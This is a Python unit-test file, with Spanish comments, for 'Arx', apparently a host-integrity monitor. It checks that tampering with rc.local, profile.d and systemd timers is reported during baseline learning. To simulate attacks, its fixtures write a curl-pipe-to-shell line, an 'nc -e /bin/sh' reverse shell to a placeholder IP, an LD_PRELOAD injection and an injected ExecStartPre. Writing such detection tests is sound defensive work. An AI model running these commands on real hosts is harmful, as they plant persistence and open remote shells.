"""v0.1.0 · W0 · mientras se aprende, cada fichero vigilado se compara con la primera muestra, como después de sellar.

La huella por grupo que usaba el aprendizaje es la de las primeras versiones (se conserva para migrar bases antiguas):
un cambio en rc.local, el inicio de shell, ld.so.conf.d, un drop-in de systemd o cron.daily mientras Arx aprendía no
salía en `learn --status`, y el manual promete que «si cambian mientras aprende, te lo dice». Ahora se compara fichero
a fichero contra la primera muestra, con la ruta en el aviso, y las piezas propias intactas de Arx no cuentan (B81).
Corre con:  python -m unittest discover -s tests
"""
import shutil  # noqa: E402
import os

os.environ["ARX_LANG"] = "es"

import io  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from contextlib import redirect_stdout  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import baseline, integrity, service  # noqa: E402

SNAP = {"sets": {"executables": [], "listen_ports": [], "services": [], "login_users": []}, "gauges": {}}


class LearningSeesEveryWatchedFile(unittest.TestCase):
    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(self.d, "s")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(self.d, "c")
        self.rc = self.write("etc/rc.local", "#!/bin/sh\nexit 0\n")
        passwd = self.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")  # la huella antigua nunca está vacía
        self.layout = {"rc_local": [self.rc], "systemd": [], "shell_init": []}
        for target, name, value in ((integrity, "groups", lambda: self.layout),
                                    (baseline, "integrity_paths", lambda: {"passwd": [passwd]}),
                                    (baseline, "suid_fingerprint", lambda: None)):
            p = mock.patch.object(target, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.b = baseline.fold(baseline.new_baseline(), SNAP)

    def write(self, name, text):
        p = os.path.join(self.d, name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        return p

    def fold(self):
        return baseline.fold(self.b, SNAP)

    def test_a_change_in_a_group_the_old_fingerprint_did_not_cover_is_reported_with_its_path(self):
        self.write("etc/rc.local", "#!/bin/sh\ncurl http://x | sh\nexit 0\n")
        self.fold()
        alert = self.b["integrity_alerts"][-1]
        self.assertIn("rc_local", alert["changed"])
        self.assertEqual(alert["paths"], [self.rc])

    def test_a_new_file_in_a_watched_place_is_reported(self):
        evil = self.write("etc/profile.d/zz.sh", "export LD_PRELOAD=/tmp/x.so\n")
        self.layout["shell_init"] = [evil]
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [evil])

    def test_nothing_changed_nothing_reported(self):
        self.fold()
        self.assertEqual(self.b.get("integrity_alerts"), [])

    def test_the_auto_learn_timer_written_after_the_first_sample_is_not_reported(self):
        _svc, tmr = service._auto_texts()
        timer = self.write("etc/systemd/system/arx-learn.timer", tmr)
        integrity.register_own(timer, tmr)
        self.layout["systemd"] = [timer]
        self.fold()
        self.assertEqual(self.b.get("integrity_alerts"), [])

    def test_an_altered_own_piece_is_reported(self):
        _svc, tmr = service._auto_texts()
        timer = self.write("etc/systemd/system/arx-learn.timer", tmr)
        integrity.register_own(timer, tmr)
        self.layout["systemd"] = [timer]
        self.fold()
        self.write("etc/systemd/system/arx-learn.timer", tmr + "ExecStartPre=/tmp/x\n")
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [timer])

    def test_status_shows_the_paths(self):
        self.write("etc/rc.local", "#!/bin/sh\nnc -e /bin/sh 1.2.3.4 9\n")
        self.fold()
        out = io.StringIO()
        with mock.patch.object(baseline, "auto_state", lambda: {}), redirect_stdout(out):
            baseline.summary(self.b)
        self.assertIn(self.rc, out.getvalue())


if __name__ == "__main__":
    unittest.main()
